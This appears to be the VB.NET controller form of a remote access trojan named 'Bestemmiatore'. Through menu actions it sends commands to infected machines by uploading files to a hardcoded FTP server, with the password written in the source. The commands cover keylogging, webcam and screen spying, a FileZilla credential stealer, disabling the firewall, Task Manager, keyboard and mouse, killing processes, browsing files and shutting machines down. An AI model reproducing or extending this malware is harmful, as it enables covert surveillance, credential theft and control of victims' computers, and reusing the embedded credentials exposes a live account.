Public Class Form1

    Dim UploadToFTP As String = "ftp://ftp.mathplusplus.altervista.org/Bestemmiatore/"
    Dim SiteTo As String = "http://mathplusplus.altervista.org/Bestemmiatore/"
    Dim Username As String = "mathplusplus"
    Dim Password As String = "corpofattiscente123A#"

    Private Sub InviaUnaMessageboxToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles InviaUnaMessageboxToolStripMenuItem.Click

        SendMessageBox.Show()

    End Sub

    Private Sub ListBox1_SelectedIndexChanged(sender As Object, e As EventArgs) Handles ListBox1.SelectedIndexChanged

        Try

            My.Settings.Computers = ListBox1.SelectedItem.ToString()
            My.Settings.Save()
            My.Settings.Reload()

        Catch ex As Exception

        End Try

    End Sub

    Private Sub Form1_Load(sender As Object, e As EventArgs) Handles MyBase.Load

        ListBox1.Items.Clear()
        Dim AllComputers As String = ""
        Dim WebClient As New System.Net.WebClient
        AllComputers = WebClient.DownloadString("http://mathplusplus.altervista.org/Bestemmiatore/Computers.txt")
        TextBox1.Text = AllComputers
        ListBox1.Items.AddRange(TextBox1.Lines)
        Timer1.Start()

    End Sub

    Private Sub OpenToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles OpenToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "CDTray" + vbNewLine + "Open")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub CloseToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles CloseToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "CDTray" + vbNewLine + "Close")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub Timer1_Tick(sender As Object, e As EventArgs) Handles Timer1.Tick



    End Sub

    Private Sub OpenASiteToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles OpenASiteToolStripMenuItem.Click

        OpenSite.Show()

    End Sub

    Private Sub ExecuteHTMLScriptToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles ExecuteHTMLScriptToolStripMenuItem.Click

        HTMLScript.Show()

    End Sub

    Private Sub ExecutePHPScriptToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles ExecutePHPScriptToolStripMenuItem.Click

        PHPScript.Show()

    End Sub

    Private Sub ExecuteBatchScriptToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles ExecuteBatchScriptToolStripMenuItem.Click

        BatchScript.Show()

    End Sub

    Private Sub BeepToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles BeepToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Beep")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub ShutdownToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles ShutdownToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Shutdown")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub RestartToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles RestartToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Restart")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub HideToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles HideToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "DesktopIcons" + vbNewLine + "Hide")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub ShowToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles ShowToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "DesktopIcons" + vbNewLine + "Show")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub HideToolStripMenuItem1_Click(sender As Object, e As EventArgs) Handles HideToolStripMenuItem1.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Taskbar" + vbNewLine + "Hide")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub ShowToolStripMenuItem1_Click(sender As Object, e As EventArgs) Handles ShowToolStripMenuItem1.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Taskbar" + vbNewLine + "Show")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub HideToolStripMenuItem2_Click(sender As Object, e As EventArgs) Handles HideToolStripMenuItem2.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "StartButton" + vbNewLine + "Hide")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub ShowToolStripMenuItem2_Click(sender As Object, e As EventArgs) Handles ShowToolStripMenuItem2.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "StartButton" + vbNewLine + "Show")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub DisableToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles DisableToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "TaskManager" + vbNewLine + "Disable")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub EnableToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles EnableToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "TaskManager" + vbNewLine + "Enable")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub ExecuteVBSScriptToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles ExecuteVBSScriptToolStripMenuItem.Click

        VBSScript.Show()

    End Sub

    Private Sub WebcamToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles WebcamToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Webcam" + vbNewLine + "Start")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")
        Webcam.Show()

    End Sub

    Private Sub UnistallRATToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles UnistallRATToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Unistall")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub MultipleKeysToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles MultipleKeysToolStripMenuItem.Click

        MultipleKeys.Show()

    End Sub

    Private Sub KeyloggerToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles KeyloggerToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Keylogger")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")
        Keylogger.Show()

    End Sub

    Private Sub SwapToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles SwapToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "MSwap")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub UnswapToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles UnswapToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "MUnswap")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub TurnOffToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles TurnOffToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "MonitorOFF")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub TurnOnToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles TurnOnToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "MonitorON")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub Button1_Click(sender As Object, e As EventArgs) Handles Button1.Click

        Me.Refresh()

        ListBox1.Items.Clear()

        Me.Refresh()

        Dim AllComputers As String = ""
        Dim WebClient As New System.Net.WebClient
        AllComputers = WebClient.DownloadString("http://mathplusplus.altervista.org/Bestemmiatore/Computers.txt")
        TextBox1.Text = AllComputers
        ListBox1.Items.AddRange(TextBox1.Lines)

        Me.Refresh()

    End Sub

    Private Sub MonitorToolStripMenuItem1_Click(sender As Object, e As EventArgs) Handles MonitorToolStripMenuItem1.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "MonitorSpyON")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")
        Monitor.Show()

    End Sub

    Private Sub HoLaFigaNelCuloToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles HoLaFigaNelCuloToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "PlayAudio" + vbNewLine + "Ho la figa nel culo")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub FileZillaStealerToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles FileZillaStealerToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "FileZilla Stealer")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")
        FileZilla_Steale.Show()

    End Sub

    Private Sub DisableToolStripMenuItem1_Click(sender As Object, e As EventArgs) Handles DisableToolStripMenuItem1.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Disable Mouse")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub EnableToolStripMenuItem1_Click(sender As Object, e As EventArgs) Handles EnableToolStripMenuItem1.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Enable Mouse")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub DisableToolStripMenuItem2_Click(sender As Object, e As EventArgs) Handles DisableToolStripMenuItem2.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Disable Keyboard")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub EnableToolStripMenuItem2_Click(sender As Object, e As EventArgs) Handles EnableToolStripMenuItem2.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Enable Keyboard")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub HideToolStripMenuItem3_Click(sender As Object, e As EventArgs) Handles HideToolStripMenuItem3.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Hide Desktop")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub ShowToolStripMenuItem3_Click(sender As Object, e As EventArgs) Handles ShowToolStripMenuItem3.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Show Desktop")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub SoundBeepToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles SoundBeepToolStripMenuItem.Click

        Sound_Beep.Show()

    End Sub

    Private Sub ProcessesManagerToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles ProcessesManagerToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Start Get All Process")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")
        ProcessesManager.Show()

    End Sub

    Private Sub MinecraftToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles MinecraftToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Kill Process" + vbNewLine + "javaw")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub CustomToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles CustomToolStripMenuItem.Click

        CustomProcess.Show()

    End Sub

    Private Sub SkypeToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles SkypeToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Kill Process" + vbNewLine + "Skype")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub FileManagerToolStripMenuItem_Click(sender As Object, e As EventArgs) Handles FileManagerToolStripMenuItem.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_DICEXPLORE.txt", "C:")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_DICEXPLORE.txt", UploadToFTP + My.Settings.Computers.ToString() + "_DICEXPLORE.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_DICEXPLORE.txt")

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Start File Exploring")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

        FileManager.Show()

    End Sub

    Private Sub DisableToolStripMenuItem3_Click(sender As Object, e As EventArgs) Handles DisableToolStripMenuItem3.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Disable Firewall")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub

    Private Sub EnableToolStripMenuItem3_Click(sender As Object, e As EventArgs) Handles EnableToolStripMenuItem3.Click

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "Enable Firewall")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub
End Class



